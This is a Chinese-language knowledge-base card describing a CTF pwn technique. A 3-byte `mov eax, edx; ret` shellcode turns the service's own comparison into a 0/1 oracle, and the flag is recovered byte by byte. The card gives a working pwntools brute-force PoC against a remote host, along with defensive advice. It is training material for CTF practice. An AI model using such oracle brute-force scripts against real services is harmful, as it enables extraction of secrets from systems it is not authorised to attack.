---
id: ctf-pwn-three-byte-shellcode-compare-oracle-bruteforce
title: 三字节 shellcode 长度限制下的比较 oracle 爆破：mov eax,edx;ret 把 flag 字节送入程序自身比较，逐位置枚举
type: scenario
domain: ctf
path: ctf/pwn
technique: three-byte-shellcode-compare-oracle-bruteforce
tags:
- ctf
- pwn
- shellcode
- length-limit
- oracle
- bruteforce
- flag-leak
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1245
  verified_at: '2026-12-14T11:59:04+08:00'
  notes: 已对照原文全文与35张图核对：三字节 shellcode 限制下用 mov eax,edx;ret（89 D0 C3）把 edx 中的 flag 字节搬到返回值，借程序自身比较（v5）返回 0/1，逐位置枚举 size 0x10..0x200 且命中时字节=i-1，原文 exp 的 remote/recvuntil 流程与循环结构均与卡内一致。卡片为通用手法卡，未含比赛名称；CTF 仅作 taxonomy 路径/标签。原文无组件版本/CVE，未设 versions。dedup 首候选为卡自身，无输出沙箱 oracle/exit-code 前缀 oracle 等为 related 非同链（本卡无输出/无计时、靠程序自身比较返回 0/1）；dup-scan 无本卡 pair。无 sources/source_url。未重跑 exp。
url: /docs/ctf/pwn/ctf-pwn-three-byte-shellcode-compare-oracle-bruteforce/
draft: false
kb_aliases:
- 三字节 shellcode
- 3-byte shellcode
- mov eax edx ret
- shellcode 长度限制
- 比较 oracle 爆破 flag
- 逐字节枚举返回值
---

## 一句话结论

当题目只允许提交 3 字节 shellcode 执行、但调用前把当前 flag 字节放进某个寄存器（原文为 edx），并在之后用程序自身的比较逻辑（把 shellcode 的返回值与用户提供的数值比较）返回 0/1 时，用最短的 `mov eax, edx; ret`（`89 D0 C3`）把 flag 字节搬到返回值，再逐位置枚举候选数值，命中比较即恢复该字节，拼出完整 flag。

## 原理

- **约束**：程序要求输入 index（目标位置）、3 字节 shellcode、"size" 数值与一个字符，随后在受限上下文执行 shellcode；flag 内容（原文变量 v3）在调用前放入寄存器参与传递（edx 保存当前字节），执行后程序把 shellcode 结果与 size 比较，并把比较结果（v5）返回给客户端。
- **为什么是 `mov eax,edx; ret`**：3 字节内无法做 syscall/write 输出；但 `mov eax, edx`（2 字节）+ `ret`（1 字节）可以把 edx 中的 flag 字节搬到返回值 eax，把「泄露字节」转化为「让程序自己比较」——程序后续逻辑会拿 eax 与用户输入比较并回传 1/0。
- **oracle 枚举**：对每个位置，枚举 size 候选 i（原文 0x10..0x200），服务返回 1 表示命中；按原文 exp 的换算，flag 字节 = `i-1`（比较逻辑存在 -1 偏移，需按目标程序确认），命中后位置 +1 继续。
- **前提**：edx（或等价寄存器）在 shellcode 执行时确实持有目标字节；比较结果可通过响应观测；每次连接状态可重置。

## 触发条件

- 题目限制 shellcode 长度为 3 字节，且无可用输出/系统调用途径（或沙箱禁止）。
- 程序在调用 shellcode 前把 flag 字节放入可被 `mov` 读取的寄存器，并在之后用用户输入与其返回值/寄存器比较、把结果返回客户端。
- 允许反复连接枚举（每次试探一个候选值）。

## 利用步骤

1. 逆向确认：shellcode 执行时哪个寄存器持有 flag 字节（原文 edx）、比较逻辑与 -1 偏移换算。
2. 连接并发送 index=当前位置，随后发送 shellcode=`mov eax, edx; ret`。
3. 发送 size 候选值 i 与其余输入，读取返回的 1 字节；为 1 时该位置字节为 `i-1`（按程序换算）。
4. 位置 +1 重复，直到收满（如到 `}`）拼出 flag。
5. 寄存器不同时换对应 2 字节 `mov eax, reg` 编码；比较对象不同则调整搬运方向。

## PoC

```python
from pwn import *
context(os='linux', arch='i386')
jm = asm('mov eax, edx; ret')   # 89 d0 c3，3 字节
flag = b''
idx = 0
while True:
    for i in range(0x10, 0x200):
        r = remote(host, port)
        r.recvuntil(b' index:')
        r.sendline(str(idx).encode())
        r.recvuntil(b'y much!')
        r.send(jm)
        r.recvuntil(b'f size:')
        r.sendline(str(i).encode())
        r.recvuntil(b'me:')
        r.send(b'a')
        r.recvline()
        leak = int(r.recv(1), 10)
        r.close()
        if leak == 1:
            flag += bytes([i - 1])
            idx += 1
            break
    if flag.endswith(b'}'):
        break
print(flag)
```

## 变体与关联

- 关联：无输出沙箱下的逐字节 oracle 见 [[binary-pwn-sandbox-escape-shellcode-cmp-timeout-oracle]]（cmp+自环超时侧信道）与 [[binary-pwn-sandbox-escape-orw-flag-byte-bruteforce-time-clean-oracle]]；本卡区别是 3 字节长度硬约束 + 借程序自身比较逻辑返回 0/1，不需要构造输出或计时。
- 变体：`xchg eax, edx` 等 2 字节编码；限制更短时可考虑单字节 `xchg`；若比较的是内存变量，可改 `mov eax,[reg]` 形态；比较结果若以不同编码返回，按响应调整判定。
- 边界：寄存器不持有目标值、比较结果不可观测或每次连接状态不复位时该原语不成立；-1 偏移等换算须按目标程序实测确认。

## 检测与防御

- 服务端/出题侧：不要把秘密放进 shellcode 可读寄存器后再做可观测比较；对连接频率/枚举次数做限制；比较结果不要直接返回给客户端；执行前清空寄存器上下文。
- 解题侧：先验证寄存器内容与返回值换算（用已知字节），再全量枚举，避免把偏移误差当失败。
